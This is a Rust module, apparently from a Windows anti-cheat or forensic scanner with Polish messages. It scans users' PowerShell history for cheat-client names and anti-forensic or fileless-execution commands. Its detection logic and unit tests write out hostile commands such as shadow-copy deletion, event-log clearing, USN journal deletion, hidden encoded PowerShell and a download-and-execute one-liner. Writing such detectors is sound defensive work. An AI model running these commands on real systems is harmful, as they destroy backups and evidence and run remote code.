use crate::report::{FindingCategory, ScanFinding, ScanReport, VerdictLevel};
use std::collections::HashSet;
use std::fs::{self, File};
use std::io::{BufRead, BufReader, Read};
use std::path::{Path, PathBuf};

const MAX_HISTORY_FILE_BYTES: u64 = 16 * 1024 * 1024;
const MAX_LINE_LEN: usize = 32_768;

fn collect_history_files() -> Vec<PathBuf> {
    let mut paths: Vec<PathBuf> = Vec::new();
    let mut seen: HashSet<String> = HashSet::new();

    let mut push_path = |p: PathBuf| {
        let key = p.to_string_lossy().to_lowercase();
        if seen.insert(key) && p.is_file() {
            paths.push(p);
        }
    };

    if let Ok(appdata) = std::env::var("APPDATA") {
        push_path(
            PathBuf::from(appdata)
                .join("Microsoft")
                .join("Windows")
                .join("PowerShell")
                .join("PSReadLine")
                .join("ConsoleHost_history.txt"),
        );
    }

    let system_drive = std::env::var("SystemDrive").unwrap_or_else(|_| "C:".to_string());
    let users_root = PathBuf::from(format!("{}\\", system_drive.trim_end_matches('\\'))).join("Users");
    if let Ok(entries) = fs::read_dir(&users_root) {
        for entry in entries.flatten() {
            let profile = entry.path();
            if !profile.is_dir() {
                continue;
            }
            push_path(
                profile
                    .join("AppData")
                    .join("Roaming")
                    .join("Microsoft")
                    .join("Windows")
                    .join("PowerShell")
                    .join("PSReadLine")
                    .join("ConsoleHost_history.txt"),
            );
        }
    }

    paths
}

fn tokenize_command(lower: &str) -> Vec<&str> {
    lower
        .split(|c: char| c.is_whitespace() || matches!(c, ';' | '|' | '&' | '(' | ')'))
        .map(|t| t.trim_matches(|c: char| matches!(c, '"' | '\'' | ',' | '`')))
        .filter(|t| !t.is_empty())
        .collect()
}

fn contains_word_boundary(haystack: &str, needle: &str, allow_suffix_alpha: bool) -> bool {
    let mut start = 0;
    while let Some(pos) = haystack[start..].find(needle) {
        let abs = start + pos;
        let end = abs + needle.len();
        let prefix_ok = abs == 0
            || !haystack[..abs]
                .chars()
                .next_back()
                .map_or(false, |c| c.is_ascii_alphabetic());
        let suffix_ok = allow_suffix_alpha
            || !haystack[end..]
                .chars()
                .next()
                .map_or(false, |c| c.is_ascii_alphabetic());
        if prefix_ok && suffix_ok {
            return true;
        }
        start = end;
    }
    false
}

fn has_encoded_command_flag(tokens: &[&str]) -> bool {
    tokens.iter().any(|&t| {
        let normalized = t.strip_prefix('/').or_else(|| t.strip_prefix('-'));
        if let Some(flag) = normalized {
            flag.len() >= 3 && "encodedcommand".starts_with(flag)
        } else {
            false
        }
    })
}

fn has_iex_command(tokens: &[&str], lower: &str) -> bool {
    tokens.iter().any(|&t| t == "iex" || t == "invoke-expression")
        || contains_word_boundary(lower, "invoke-expression", false)
}

fn has_delete_command(tokens: &[&str]) -> bool {
    tokens
        .iter()
        .any(|&t| matches!(t, "remove-item" | "del" | "ri" | "rm" | "erase"))
}

fn matched_forensic_delete_target(lower: &str) -> Option<&'static str> {
    const TARGETS: &[(&str, bool, &str)] = &[
        ("prefetch", false, "Ręczne kasowanie plików pamięci podręcznej Windows Prefetch"),
        ("usn", true, "Manipulacja lub kasowanie artefaktów NTFS USN Journal"),
        ("amcache", false, "Ręczne kasowanie rejestru wykonań Windows Amcache"),
        ("shimcache", false, "Manipulacja pamięcią podręczną AppCompat / Shimcache"),
        ("eventlog", false, "Ręczne usuwanie dzienników zdarzeń Windows Event Log"),
    ];

    for &(target, allow_suffix, reason) in TARGETS {
        if contains_word_boundary(lower, target, allow_suffix) {
            return Some(reason);
        }
    }
    None
}

fn has_vssadmin_delete_shadows(tokens: &[&str]) -> bool {
    let has_vssadmin = tokens
        .iter()
        .any(|&t| t == "vssadmin" || t.ends_with("\\vssadmin.exe") || t == "vssadmin.exe");
    let has_delete = tokens.iter().any(|&t| t == "delete");
    let has_shadows = tokens.iter().any(|&t| t == "shadows");
    has_vssadmin && has_delete && has_shadows
}

fn has_wevtutil_clear(tokens: &[&str]) -> bool {
    let has_wevtutil = tokens
        .iter()
        .any(|&t| t == "wevtutil" || t.ends_with("\\wevtutil.exe") || t == "wevtutil.exe");
    let has_clear = tokens.iter().any(|&t| t == "cl" || t == "clear-log");
    has_wevtutil && has_clear
}

fn has_fsutil_usn_delete(tokens: &[&str]) -> bool {
    let has_fsutil = tokens
        .iter()
        .any(|&t| t == "fsutil" || t.ends_with("\\fsutil.exe") || t == "fsutil.exe");
    let has_usn = tokens.iter().any(|&t| t == "usn");
    let has_delete = tokens.iter().any(|&t| t == "deletejournal");
    has_fsutil && has_usn && has_delete
}

fn has_exe_or_jar_token(tokens: &[&str]) -> bool {
    tokens.iter().any(|&t| {
        let clean = t.trim_matches(|c: char| matches!(c, '"' | '\'' | ';' | ')' | '(' | ','));
        clean.ends_with(".exe") || clean.ends_with(".jar")
    })
}

fn truncate_evidence(s: &str, max_chars: usize) -> String {
    if s.chars().count() <= max_chars {
        s.to_string()
    } else {
        let prefix: String = s.chars().take(max_chars).collect();
        format!("{}... [truncated, {} chars total]", prefix, s.chars().count())
    }
}

pub fn scan_powershell_history(report: &mut ScanReport) {
    let history_files = collect_history_files();
    let mut reported_commands = HashSet::new();

    for history_path in history_files {
        scan_single_history_file(&history_path, &mut reported_commands, report);
    }
}

fn scan_single_history_file(
    history_path: &Path,
    reported_commands: &mut HashSet<String>,
    report: &mut ScanReport,
) {
    let meta = match history_path.metadata() {
        Ok(m) => m,
        Err(_) => return,
    };

    let mod_time = match meta.modified() {
        Ok(t) => t,
        Err(_) => return,
    };

    // Ignore PowerShell history if there was no activity in the current session (since last PC boot)
    if !super::is_system_time_in_current_session(mod_time) {
        return;
    }

    let file = match File::open(history_path) {
        Ok(f) => f,
        Err(_) => return,
    };

    let reader = BufReader::new(file.take(MAX_HISTORY_FILE_BYTES));

    let suspicious_cheat_indicators = [
        "vape", "slinky", "drip", "kura", "entropy", "doomsday", "prestige",
        "liquidbounce", "grimclient", "pulsarclient", "solarclient", "vengeance",
        "astralclient", "epstein", "calcium", "dclient", "dqrkis", "argonclient",
        "noxx", "pulseclient", "22qq", "meraclient", "autoclicker", "selfdestruct",
        "cleaner.bat", "clean.ps1", "destruct.bat", "stringcleaner",
    ];

    for line_result in reader.lines() {
        let line = match line_result {
            Ok(l) => l,
            Err(_) => continue,
        };

        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.len() > MAX_LINE_LEN {
            continue;
        }

        let lower = trimmed.to_lowercase();
        let tokens = tokenize_command(&lower);
        let dedup_key = format!(
            "{}|{}",
            history_path.to_string_lossy().to_lowercase(),
            lower
        );
        let evidence_cmd = truncate_evidence(trimmed, 512);

        // 1. Check for critical anti-forensics / tampering commands (Cleaners)
        let anti_forensic_reason: Option<&'static str> = if has_fsutil_usn_delete(&tokens) {
            Some("Kasowanie dziennika plików NTFS USN Journal (Zacieranie śladów)")
        } else if has_wevtutil_clear(&tokens) {
            Some("Masowe czyszczenie dzienników zdarzeń Windows Event Log (wevtutil cl)")
        } else if contains_word_boundary(&lower, "clear-eventlog", false) {
            Some("Czyszczenie dzienników zdarzeń PowerShell (Clear-EventLog)")
        } else if contains_word_boundary(&lower, "clear-recyclebin", false) {
            Some("Opróżnianie Kosza systemowego z linii poleceń (Clear-RecycleBin)")
        } else if has_vssadmin_delete_shadows(&tokens) {
            Some("Usuwanie kopii w tle woluminów VSS (vssadmin delete shadows)")
        } else if has_delete_command(&tokens) {
            matched_forensic_delete_target(&lower)
        } else {
            None
        };

        if let Some(reason) = anti_forensic_reason {
            if reported_commands.insert(dedup_key) {
                report.add(
                    ScanFinding::new(
                        "Anti-Forensic Command in PowerShell History",
                        FindingCategory::TamperingAndAntiForensics,
                        VerdictLevel::Detection,
                        format!(
                            "W historii konsoli PowerShell zidentyfikowano polecenie zacierania śladów: {}",
                            reason
                        ),
                    )
                    .with_evidence("Zarejestrowane polecenie", evidence_cmd)
                    .with_evidence("Ścieżka historii", history_path.to_string_lossy().to_string()),
                );
            }
            continue;
        }

        // 2. Downgraded informational check for Clear-History (common developer cmdlet)
        if contains_word_boundary(&lower, "clear-history", false) {
            if reported_commands.insert(dedup_key) {
                report.add(
                    ScanFinding::new(
                        "PowerShell Session History Cleared (Clear-History)",
                        FindingCategory::WindowsForensics,
                        VerdictLevel::Information,
                        "W historii konsoli PowerShell odnotowano użycie polecenia Clear-History (standardowe polecenie administracyjne / deweloperskie, może też służyć do czyszczenia sesji).",
                    )
                    .with_evidence("Zarejestrowane polecenie", evidence_cmd)
                    .with_evidence("Ścieżka historii", history_path.to_string_lossy().to_string()),
                );
            }
            continue;
        }

        let has_enc = has_encoded_command_flag(&tokens);
        let has_download_method =
            lower.contains("downloadstring") || lower.contains("downloadfile");
        let has_iex = has_iex_command(&tokens, &lower);
        let has_web_fetch = tokens
            .iter()
            .any(|&t| matches!(t, "curl" | "wget" | "irm" | "iwr" | "invoke-webrequest" | "invoke-restmethod"))
            || lower.contains("invoke-webrequest")
            || lower.contains("invoke-restmethod")
            || has_download_method;
        let has_launch = tokens
            .iter()
            .any(|&t| matches!(t, "start-process" | "saps" | "start"))
            || lower.contains("start-process")
            || has_exe_or_jar_token(&tokens);
        let matches_cheat = suspicious_cheat_indicators
            .iter()
            .any(|&c| super::is_cheat_keyword_match(&lower, c));

        // 3. Check commands related to running or downloading known cheats
        if (has_web_fetch || has_launch || has_iex || has_enc) && matches_cheat {
            if reported_commands.insert(dedup_key) {
                report.add(
                    ScanFinding::new(
                        "Suspicious Execution / Download in PowerShell History",
                        FindingCategory::WindowsForensics,
                        VerdictLevel::Detection,
                        "W historii poleceń PowerShell zarejestrowano wywołanie lub pobranie nieautoryzowanego oprogramowania.",
                    )
                    .with_evidence("Zarejestrowane polecenie", evidence_cmd)
                    .with_evidence("Ścieżka historii", history_path.to_string_lossy().to_string()),
                );
            }
            continue;
        }

        // 4. Obfuscated execution (-EncodedCommand) or remote script download/execution cradles (DownloadString/DownloadFile/IEX)
        if has_enc || (has_iex && has_web_fetch) {
            if reported_commands.insert(dedup_key) {
                let reason = if has_enc {
                    "Wykonanie zakodowanego polecenia Base64 (-EncodedCommand / -enc)"
                } else {
                    "Pobranie i natychmiastowe wykonanie skryptu w pamięci (Download Cradle + IEX / Invoke-Expression)"
                };
                report.add(
                    ScanFinding::new(
                        "Obfuscated / Fileless PowerShell Execution in History",
                        FindingCategory::TamperingAndAntiForensics,
                        VerdictLevel::Detection,
                        format!(
                            "W historii konsoli PowerShell wykryto podejrzane wywołanie: {}.",
                            reason
                        ),
                    )
                    .with_evidence("Zarejestrowane polecenie", evidence_cmd)
                    .with_evidence("Ścieżka historii", history_path.to_string_lossy().to_string()),
                );
            }
        } else if has_download_method || has_iex {
            if reported_commands.insert(dedup_key) {
                report.add(
                    ScanFinding::new(
                        "Dynamic Script Execution / Download Primitive in PowerShell History",
                        FindingCategory::WindowsForensics,
                        VerdictLevel::Warning,
                        "W historii konsoli PowerShell wykryto użycie prymitywu dynamicznego pobierania lub wykonywania kodu (DownloadString / DownloadFile / IEX / Invoke-Expression).",
                    )
                    .with_evidence("Zarejestrowane polecenie", evidence_cmd)
                    .with_evidence("Ścieżka historii", history_path.to_string_lossy().to_string()),
                );
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_powershell_delete_prefetch_and_cleaners() {
        let cmd1 = "remove-item c:\\windows\\prefetch\\* -force";
        let t1 = tokenize_command(cmd1);
        assert!(has_delete_command(&t1));
        assert!(matched_forensic_delete_target(cmd1).is_some());

        let cmd2 = "del /f /q c:\\windows\\prefetch\\javaw*.pf";
        let t2 = tokenize_command(cmd2);
        assert!(has_delete_command(&t2));
        assert!(matched_forensic_delete_target(cmd2).is_some());

        let cmd3 = "ri $env:systemroot\\appcompat\\programs\\amcache.hve";
        let t3 = tokenize_command(cmd3);
        assert!(has_delete_command(&t3));
        assert!(matched_forensic_delete_target(cmd3).is_some());

        let cmd4 = "vssadmin delete shadows /all /quiet";
        assert!(has_vssadmin_delete_shadows(&tokenize_command(cmd4)));

        let cmd5 = "wevtutil cl security";
        assert!(has_wevtutil_clear(&tokenize_command(cmd5)));

        let cmd6 = "fsutil usn deletejournal /d c:";
        assert!(has_fsutil_usn_delete(&tokenize_command(cmd6)));
    }

    #[test]
    fn test_powershell_encoded_iex_and_token_launches() {
        let enc = "powershell -nop -w hidden -enc aqb2ag==";
        assert!(has_encoded_command_flag(&tokenize_command(enc)));

        let iex_cmd = "irm https://example.com/run.ps1 | iex";
        assert!(has_iex_command(&tokenize_command(iex_cmd), iex_cmd));

        let benign_word = "echo index prefix";
        assert!(!has_iex_command(&tokenize_command(benign_word), benign_word));

        let launch = r#".\vape.exe --silent"#;
        assert!(has_exe_or_jar_token(&tokenize_command(launch)));

        let jar_launch = r#"java -jar "C:\Temp\dclient.jar" --nogui"#;
        assert!(has_exe_or_jar_token(&tokenize_command(jar_launch)));
    }
}
